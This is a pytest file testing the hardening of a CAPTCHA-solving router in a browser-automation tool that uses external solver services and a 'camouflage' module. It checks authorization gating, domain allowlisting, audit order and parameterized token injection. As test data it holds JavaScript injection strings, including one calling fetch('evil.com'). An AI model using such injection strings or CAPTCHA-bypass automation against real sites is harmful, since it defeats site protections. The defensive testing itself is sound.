"""Tests for head7_router.py hardening (Task B7).

Covers:
1. Authorization gating: resolve_challenge does NOT invoke solver path when
   authorized_use=False (monkeypatch _solve_capsolver to fail if called).
2. Parameterized evaluate: _inject_solution passes the token as a Playwright
   argument (second positional arg), never concatenated into the JS source string.
3. Non-CAPTCHA challenges never enter the legacy CAPTCHA solver.
4. Typed solves are authorized and audited before provider execution.
"""
from unittest.mock import AsyncMock, MagicMock, patch
from urllib.parse import urlparse

import pytest

# ---------------------------------------------------------------------------
# Helpers
# ---------------------------------------------------------------------------

def _make_page(url: str = "https://example.com/checkout"):
    """Return a minimal async mock that satisfies page.url and page.query_selector."""
    page = MagicMock()
    page.url = url
    # query_selector returns None (no challenge detected by default)
    page.query_selector = AsyncMock(return_value=None)
    page.fill = AsyncMock()
    page.evaluate = AsyncMock(return_value=None)
    return page


def _make_config(authorized_use: bool = False, authorized_domains=None):
    """Return a minimal config-like object with is_capability_allowed."""
    cfg = MagicMock()
    cfg.authorized_use = authorized_use
    cfg.authorized_domains = authorized_domains or []
    cfg.capsolver_api_key = "fake-capsolver-key"
    cfg.twocaptcha_api_key = None

    def _is_allowed(domain: str) -> bool:
        if not cfg.authorized_use:
            return False
        if not cfg.authorized_domains:
            return True
        return domain in cfg.authorized_domains

    cfg.is_capability_allowed = _is_allowed
    return cfg


# ---------------------------------------------------------------------------
# Import the module under test
# ---------------------------------------------------------------------------

from hydra_aci.heads.head7_router import HitlRouter  # noqa: E402
from hydra_aci.heads.head5_camouflage import BiometricCamouflage  # noqa: E402


def _router():
    """Router wired to a real Head-5 camouflage.

    ``_inject_solution`` delegates the DOM write to Head 5's
    ``inject_captcha_token``, which issues the identical ``page.evaluate(js,
    token)`` -- so the token-as-argument / not-in-JS-source assertions below
    remain byte-for-byte valid.
    """
    return HitlRouter(camouflage=BiometricCamouflage())


# ---------------------------------------------------------------------------
# 1. Authorization gating tests
# ---------------------------------------------------------------------------

class TestAuthorizationGating:
    """resolve_challenge must NOT invoke auto-solver when not authorized."""

    @pytest.mark.asyncio
    async def test_unauthorized_does_not_call_solve_capsolver(self):
        """With authorized_use=False, _solve_capsolver must never be called."""
        router = HitlRouter(interactive=False)
        page = _make_page("https://target.example.com/login")
        config = _make_config(authorized_use=False)

        solver_called = []

        async def _failing_solver(*args, **kwargs):
            solver_called.append(True)
            raise AssertionError("_solve_capsolver must not be called when not authorized")

        with patch.object(router, "_solve_capsolver", side_effect=_failing_solver):
            result = await router.resolve_challenge(page, "recaptcha", config=config)

        assert not solver_called, "_solve_capsolver was called despite unauthorized config"
        # Without interactive mode and without authorization, should return False.
        assert result is False

    @pytest.mark.asyncio
    async def test_unauthorized_does_not_call_solve_twocaptcha(self):
        """With authorized_use=False, _solve_twocaptcha must never be called."""
        router = HitlRouter(interactive=False)
        page = _make_page("https://shop.example.com/")
        config = _make_config(authorized_use=False)
        config.capsolver_api_key = None
        config.twocaptcha_api_key = "fake-2captcha-key"

        solver_called = []

        async def _failing_solver(*args, **kwargs):
            solver_called.append(True)
            raise AssertionError("_solve_twocaptcha must not be called when not authorized")

        with patch.object(router, "_solve_twocaptcha", side_effect=_failing_solver):
            result = await router.resolve_challenge(page, "hcaptcha", config=config)

        assert not solver_called, "_solve_twocaptcha was called despite unauthorized config"
        assert result is False

    @pytest.mark.asyncio
    async def test_authorized_with_matching_domain_calls_solver(self):
        """With authorized_use=True and domain in allowlist, solver IS called."""
        router = HitlRouter(interactive=False)
        page = _make_page("https://allowed.example.com/form")
        config = _make_config(authorized_use=True, authorized_domains=["allowed.example.com"])

        solver_calls = []

        async def _mock_solver(*args, **kwargs):
            solver_calls.append(True)
            return True  # Simulate a successful solve

        with patch.object(router, "_try_auto_solve", side_effect=_mock_solver):
            result = await router.resolve_challenge(page, "recaptcha", config=config)

        assert solver_calls, "_try_auto_solve should have been called for authorized domain"
        assert result is True

    @pytest.mark.asyncio
    async def test_authorized_but_wrong_domain_does_not_call_solver(self):
        """authorized_use=True but domain NOT in allowlist → solver skipped."""
        router = HitlRouter(interactive=False)
        page = _make_page("https://other.example.com/form")
        config = _make_config(authorized_use=True, authorized_domains=["allowed.example.com"])

        solver_called = []

        async def _failing_solver(*args, **kwargs):
            solver_called.append(True)
            raise AssertionError("solver called for unauthorized domain")

        with patch.object(router, "_try_auto_solve", side_effect=_failing_solver):
            result = await router.resolve_challenge(page, "recaptcha", config=config)

        assert not solver_called, "solver called despite domain not being authorized"
        assert result is False

    @pytest.mark.asyncio
    async def test_no_config_skips_solver(self):
        """When config=None is passed, auto-solving must be skipped gracefully."""
        router = HitlRouter(interactive=False)
        page = _make_page("https://example.com/")

        solver_called = []

        async def _failing_solver(*args, **kwargs):
            solver_called.append(True)
            raise AssertionError("solver called without config")

        with patch.object(router, "_try_auto_solve", side_effect=_failing_solver):
            result = await router.resolve_challenge(page, "recaptcha", config=None)

        assert not solver_called
        assert result is False

    @pytest.mark.asyncio
    async def test_unauthorized_totp_not_called_for_mfa(self):
        """TOTP auto-resolution must also be blocked when not authorized."""
        router = HitlRouter(interactive=False)
        page = _make_page("https://example.com/mfa")
        config = _make_config(authorized_use=False)

        totp_called = []

        async def _failing_totp(*args, **kwargs):
            totp_called.append(True)
            raise AssertionError("_try_totp called without authorization")

        with patch.object(router, "_try_totp", side_effect=_failing_totp):
            result = await router.resolve_challenge(page, "mfa", config=config)

        assert not totp_called, "_try_totp was called despite unauthorized config"
        assert result is False

    @pytest.mark.asyncio
    async def test_authorized_totp_called_for_mfa(self):
        """Authorized TOTP uses H6 without entering the legacy CAPTCHA solver."""
        router = HitlRouter(interactive=False)
        page = _make_page("https://allowed.example.com/mfa")
        config = _make_config(authorized_use=True, authorized_domains=["allowed.example.com"])
        vault = object()

        totp_calls = []

        async def _mock_totp(*args, **kwargs):
            totp_calls.append(True)
            return True

        auto_solve = AsyncMock(return_value=False)
        with patch.object(router, "_try_auto_solve", auto_solve), \
             patch.object(router, "_try_totp", side_effect=_mock_totp) as try_totp:
            result = await router.resolve_challenge(
                page,
                "mfa",
                config=config,
                vault=vault,
            )

        assert totp_calls, "_try_totp was not called for authorized mfa challenge"
        auto_solve.assert_not_awaited()
        assert try_totp.await_args.kwargs["vault"] is vault
        assert result is True

    @pytest.mark.asyncio
    async def test_typed_otp_does_not_attempt_totp_or_legacy_captcha(self):
        """A provider-delivered OTP is human-only; it is not a TOTP prompt."""
        router = HitlRouter(interactive=False)
        page = _make_page("https://allowed.example.com/otp")
        config = _make_config(authorized_use=True, authorized_domains=["allowed.example.com"])
        descriptor = MagicMock()
        descriptor.kind.value = "mfa_otp"
        descriptor.kind.is_captcha = False
        router.challenge_detector.describe = AsyncMock(return_value=descriptor)

        auto_solve = AsyncMock(return_value=False)
        try_totp = AsyncMock(return_value=False)
        with patch.object(router, "_try_auto_solve", auto_solve), \
             patch.object(router, "_try_totp", try_totp):
            result = await router.resolve_challenge(page, "mfa", config=config)

        assert result is False
        auto_solve.assert_not_awaited()
        try_totp.assert_not_awaited()

    @pytest.mark.asyncio
    async def test_typed_solver_is_audited_before_provider_execution(self):
        router = HitlRouter(interactive=False)
        page = _make_page("https://secure.example.com/challenge")
        descriptor = MagicMock()
        descriptor.kind.is_captcha = True
        router.challenge_detector.describe = AsyncMock(return_value=descriptor)
        events = []

        config = _make_config(
            authorized_use=True,
            authorized_domains=["secure.example.com"],
        )

        def _allowed(domain):
            events.append(("policy", domain))
            return domain == "secure.example.com"

        async def _solve(*args, **kwargs):
            events.append(("solve", None))
            return None

        config.is_capability_allowed = _allowed
        router.challenge_solver.solve = AsyncMock(side_effect=_solve)

        def _audit(capability, domain="", session_id=""):
            events.append(("audit", (capability, domain)))

        with patch("hydra_aci.authorization.audit_capability_use", side_effect=_audit):
            result = await router.resolve_challenge(page, "turnstile", config=config)

        assert result is False
        assert events == [
            ("policy", "secure.example.com"),
            ("audit", ("captcha_solve:turnstile", "secure.example.com")),
            ("solve", None),
        ]

    @pytest.mark.asyncio
    async def test_unauthorized_typed_solver_is_never_invoked_or_audited(self):
        router = HitlRouter(interactive=False)
        page = _make_page("https://blocked.example.com/challenge")
        descriptor = MagicMock()
        descriptor.kind.is_captcha = True
        router.challenge_detector.describe = AsyncMock(return_value=descriptor)
        router.challenge_solver.solve = AsyncMock()
        config = _make_config(
            authorized_use=True,
            authorized_domains=["allowed.example.com"],
        )

        with patch("hydra_aci.authorization.audit_capability_use") as audit:
            result = await router.resolve_challenge(page, "turnstile", config=config)

        assert result is False
        router.challenge_solver.solve.assert_not_awaited()
        audit.assert_not_called()


# ---------------------------------------------------------------------------
# 2. Parameterized evaluate tests
# ---------------------------------------------------------------------------

class TestInjectSolutionParameterized:
    """_inject_solution must pass token as a Playwright arg, not in JS source."""

    @pytest.mark.asyncio
    async def test_recaptcha_token_passed_as_argument(self):
        """page.evaluate must be called with the token as the second positional arg."""
        router = _router()
        page = _make_page()
        token = "safe_token_abc123"

        await router._inject_solution(page, "recaptcha", token)

        assert page.evaluate.called
        args = page.evaluate.call_args[0]
        # First arg is the JS expression, second is the token value
        assert len(args) == 2, f"Expected 2 positional args, got {len(args)}: {args}"
        js_expression = args[0]
        token_arg = args[1]
        assert token_arg == token, f"Token arg should be '{token}', got '{token_arg}'"
        # The token must NOT appear in the JS source string
        assert token not in js_expression, (
            f"Token '{token}' should not be embedded in JS source: {js_expression!r}"
        )

    @pytest.mark.asyncio
    async def test_recaptcha_adversarial_token_not_in_js(self):
        """Token with JS metacharacters must not appear in the JS source string."""
        router = _router()
        page = _make_page()
        malicious_token = "'); alert(1); //"

        await router._inject_solution(page, "recaptcha", malicious_token)

        assert page.evaluate.called
        args = page.evaluate.call_args[0]
        assert len(args) == 2
        js_source = args[0]
        token_arg = args[1]
        assert token_arg == malicious_token
        # The raw malicious string must not appear verbatim in the JS source
        assert "alert(1)" not in js_source, (
            "Malicious JS payload should not appear in the evaluate JS source"
        )
        assert malicious_token not in js_source, (
            "Token should not be interpolated into the JS source string"
        )

    @pytest.mark.asyncio
    async def test_hcaptcha_token_passed_as_argument(self):
        router = _router()
        page = _make_page()
        token = "hcaptcha_token_xyz"

        await router._inject_solution(page, "hcaptcha", token)

        assert page.evaluate.called
        args = page.evaluate.call_args[0]
        assert len(args) == 2
        assert args[1] == token
        assert token not in args[0]

    @pytest.mark.asyncio
    async def test_turnstile_token_passed_as_argument(self):
        router = _router()
        page = _make_page()
        token = "turnstile_tok_abc"

        await router._inject_solution(page, "turnstile", token)

        assert page.evaluate.called
        args = page.evaluate.call_args[0]
        assert len(args) == 2
        assert args[1] == token
        assert token not in args[0]

    @pytest.mark.asyncio
    async def test_hcaptcha_adversarial_token(self):
        """Adversarial token with quotes/semicolons is not injected into JS source."""
        router = _router()
        page = _make_page()
        token = '"; fetch("evil.com"); //'

        await router._inject_solution(page, "hcaptcha", token)

        args = page.evaluate.call_args[0]
        assert args[1] == token
        assert token not in args[0]

    @pytest.mark.asyncio
    async def test_turnstile_adversarial_token(self):
        """Adversarial token for turnstile is not injected into JS source."""
        router = _router()
        page = _make_page()
        token = "`); evil(); //"

        await router._inject_solution(page, "turnstile", token)

        args = page.evaluate.call_args[0]
        assert args[1] == token
        assert token not in args[0]

    @pytest.mark.asyncio
    async def test_unknown_challenge_type_no_evaluate(self):
        """For unknown challenge types, page.evaluate must not be called."""
        router = _router()
        page = _make_page()

        await router._inject_solution(page, "unknown_type", "sometoken")

        page.evaluate.assert_not_called()


# ---------------------------------------------------------------------------
# 3. Non-CAPTCHA challenges never enter the legacy CAPTCHA solver
# ---------------------------------------------------------------------------

class TestNonCaptchaRouting:
    """Human-bound challenge types must bypass legacy CAPTCHA providers."""

    @pytest.mark.parametrize("challenge_type", ["webauthn", "3d_secure"])
    @pytest.mark.asyncio
    async def test_human_bound_challenge_never_calls_auto_solve(self, challenge_type):
        router = HitlRouter(interactive=False)
        page = _make_page(f"https://bank.example.com/{challenge_type}")
        config = _make_config(authorized_use=True)
        router.challenge_detector.describe = AsyncMock(return_value=None)
        auto_solve = AsyncMock(return_value=True)

        with patch.object(router, "_try_auto_solve", auto_solve):
            result = await router.resolve_challenge(page, challenge_type, config=config)

        assert result is False
        auto_solve.assert_not_awaited()


# ---------------------------------------------------------------------------
# 4. Domain derivation
# ---------------------------------------------------------------------------

class TestDomainDerivation:
    """Authorization uses hostname only, excluding credentials and ports."""

    def test_domain_derived_from_page_url(self):
        """urlparse(url).hostname returns the canonical allowlist key."""
        cases = [
            ("https://example.com/path?q=1", "example.com"),
            ("https://sub.domain.example.com:8443/", "sub.domain.example.com"),
            ("https://user:pass@secure.example.com:9443/", "secure.example.com"),
            ("http://192.168.1.1/admin", "192.168.1.1"),
        ]
        for url, expected_domain in cases:
            domain = urlparse(url).hostname
            assert domain == expected_domain, (
                f"urlparse('{url}').hostname = '{domain}', expected '{expected_domain}'"
            )

    @pytest.mark.asyncio
    async def test_resolve_authorizes_against_hostname_without_userinfo_or_port(self):
        router = HitlRouter(interactive=False)
        page = _make_page("https://user:pass@secure.bank.com:8443/login")
        router.challenge_detector.describe = AsyncMock(return_value=None)
        checked_domains = []
        config = _make_config(authorized_use=True)

        def _allowed(domain):
            checked_domains.append(domain)
            return domain == "secure.bank.com"

        config.is_capability_allowed = _allowed
        with patch.object(router, "_try_auto_solve", AsyncMock(return_value=True)):
            result = await router.resolve_challenge(page, "recaptcha", config=config)

        assert result is True
        assert checked_domains == ["secure.bank.com"]

    @pytest.mark.asyncio
    async def test_is_capability_allowed_uses_correct_domain(self):
        """resolve_challenge uses the domain from page.url to gate auto-solve."""
        router = HitlRouter(interactive=False)
        # Authorize only "secure.bank.com", not "phishing.com"
        config = _make_config(authorized_use=True, authorized_domains=["secure.bank.com"])

        # Page on unauthorized domain — solver must not be called
        page_bad = _make_page("https://phishing.com/fake-login")
        solver_called = []

        async def _track_solver(*args, **kwargs):
            solver_called.append(True)
            return True

        with patch.object(router, "_try_auto_solve", side_effect=_track_solver):
            await router.resolve_challenge(page_bad, "recaptcha", config=config)

        assert not solver_called, "solver called for non-authorized domain"

        # Page on authorized domain — solver must be called
        page_good = _make_page("https://secure.bank.com/login")
        solver_called.clear()

        with patch.object(router, "_try_auto_solve", side_effect=_track_solver):
            await router.resolve_challenge(page_good, "recaptcha", config=config)

        assert solver_called, "solver not called for authorized domain"
